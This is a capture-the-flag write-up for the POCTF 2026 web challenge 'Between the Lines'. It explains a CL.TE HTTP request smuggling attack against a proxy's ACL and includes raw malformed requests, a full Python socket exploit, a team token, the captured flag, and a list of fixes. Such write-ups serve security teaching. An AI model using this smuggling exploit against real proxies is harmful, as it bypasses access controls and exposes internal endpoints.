---
event: POCTF 2026
category: Web
wave: 7
points: 139
status: solved
date: 2026-11-27
tags:
  - ctf/poctf
---

# Between the Lines

> [!info] Challenge
> **POCTF 2026** · Web · Wave 7 · 139 pts
> A reverse proxy sits in front of an application server, and the two don't agree on how an HTTP/1.1 request ends. The proxy enforces an ACL (`GET /internal/* → 403`); the back-end exposes an internal endpoint the proxy pretends doesn't exist. Exploit the disagreement to reach it.

*Challenge page*

![Challenge page|700](W7-between%20the%20lines_1.png)

<br>

> [!quote] Given
> - Host `between-the-lines.pointeroverflowctf.com`, **port 9008**, plain HTTP/1.1 (raw TCP, not 443).
> - `GET /` → "back-end ready. /echo accepts POST. /internal/* restricted." (`Server: aperture-telephone/0.1`)
> - `POST /echo` echoes the request body.
> - `GET /internal/*` → 403 at the proxy.
> - Session token presented to the internal endpoint via an `X-Team-Token` header.

> [!warning] This one needs a raw socket
> HTTP request smuggling depends on sending deliberately malformed framing (conflicting `Content-Length` / `Transfer-Encoding`, raw `\r\n`). A browser normalises all of that away, so `fetch`/DevTools can't do it. Solve it with a raw TCP socket (`python3` sockets or `nc`) against port 9008.

---

## 1 · Find the disagreement (CL.TE)

Send one request carrying **both** `Content-Length` and `Transfer-Encoding: chunked`, with a chunked body that decodes to nothing (`0\r\n\r\n`), to `/echo`:

```http
POST /echo HTTP/1.1
Host: between-the-lines.pointeroverflowctf.com
Content-Type: text/plain
Content-Length: <len of the whole body below>
Transfer-Encoding: chunked

0

```

`/echo` came back `(empty)`. That is the tell: the **proxy used `Content-Length`** (it forwarded the whole body as one piece) while the **back-end used `Transfer-Encoding`** (it chunk-decoded `0\r\n\r\n` to an empty body). Front says Content-Length, back says Transfer-Encoding: a classic **CL.TE** desync.

---

## 2 · Smuggle past the ACL

Because the two parsers split the byte stream differently, I can hide a second request inside the first. The proxy sees only `POST /echo` (allowed, so its `/internal/*` ACL never fires) and forwards everything. The back-end finishes the empty chunked body at `0\r\n\r\n`, then treats the **trailing bytes as a brand-new request** that the proxy never inspected:

```http
POST /echo HTTP/1.1
Host: between-the-lines.pointeroverflowctf.com
Content-Type: text/plain
Content-Length: 134
Transfer-Encoding: chunked

0

GET /internal/flag HTTP/1.1
Host: between-the-lines.pointeroverflowctf.com
X-Team-Token: WEB8.1511.83.59cfa4748ee38fd8.1795760778.V7UXS36N5OBTWR3BDD5RIWIB62
Connection: close

```

The smuggled request must be a **clean, bodyless GET** so the back-end answers it immediately (an earlier attempt with a `Content-Length` larger than the bytes supplied just made the back-end hang waiting for a body). The reader then gets two responses on the connection: the `(empty)` echo, then the back-end's answer to `/internal/flag`.

Full exploit (run from a machine with raw internet access to port 9008):

```python
import socket
HOST, PORT = "between-the-lines.pointeroverflowctf.com", 9008
TOKEN = "WEB8.1511.83.59cfa4748ee38fd8.1795760778.V7UXS36N5OBTWR3BDD5RIWIB62"

def send(raw, wait=6.0):
    s = socket.create_connection((HOST, PORT), 10); s.sendall(raw); s.settimeout(wait)
    out = b""
    try:
        while True:
            d = s.recv(65535)
            if not d: break
            out += d
    except socket.timeout: pass
    s.close(); return out.decode("latin1")

smug = (f"GET /internal/flag HTTP/1.1\r\nHost: {HOST}\r\n"
        f"X-Team-Token: {TOKEN}\r\nConnection: close\r\n\r\n")
body = "0\r\n\r\n" + smug                      # chunked terminator, then the hidden request
payload = (f"POST /echo HTTP/1.1\r\nHost: {HOST}\r\nContent-Type: text/plain\r\n"
           f"Content-Length: {len(body)}\r\nTransfer-Encoding: chunked\r\n\r\n{body}")
print(send(payload.encode("latin1")))
```

> [!success] Second response (the smuggled /internal/flag)
> ```
> HTTP/1.1 200 OK
> Content-Length: 59
> Server: aperture-telephone/0.1
>
> POCTF{83.1511.59cfa4748ee38fd8.S2MDYM54G6MLMUGJEYXWCW672S}
> ```

*Exploit output*

![Exploit output|700](W7-between%20the%20lines_result.png)

---

## 🚩 Flag

> [!check] Solved
> `POCTF{83.1511.59cfa4748ee38fd8.S2MDYM54G6MLMUGJEYXWCW672S}`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **HTTP request smuggling (CL.TE).** When a front proxy and a back-end disagree on which header frames the body, one request's trailing bytes become a second, uninspected request. Here the proxy trusted `Content-Length` and the back-end trusted `Transfer-Encoding`, so a request the proxy read as a single `POST /echo` was two requests to the back-end.
> - **The ACL was enforced by the wrong parser.** `/internal/*` was blocked at the proxy, but the smuggled request reached the back-end without ever passing the proxy's view of the path. Access control has to be enforced where the request is actually routed, not on a parse that an attacker can desynchronise.
> - **Detecting direction cheaply.** A request with both `Content-Length` and `Transfer-Encoding` whose chunked body decodes to empty makes an echo endpoint return empty on CL.TE (proxy=CL forwards all, back-end=TE decodes to nothing). The echo's content is a free oracle for which side parsed what.
> - **Keep the smuggled request self-contained.** A bodyless GET answers immediately; a `Content-Length` that overshoots the bytes you sent makes the back-end block waiting for a body, and you see only the first response.
> - **Fix:** reject any request carrying both `Content-Length` and `Transfer-Encoding`, normalise requests to one framing at the edge, and make the proxy and back-end use the same HTTP parser. Don't rely on a path ACL in front of a parser that disagrees with the origin.
> - Related: [[W1-The Shape of Query]], [[W2-Poisoned Well]], [[W3-No Structure Required]], [[W4-The Logic Inside]], [[W5-The Apparatus, Levitation]]
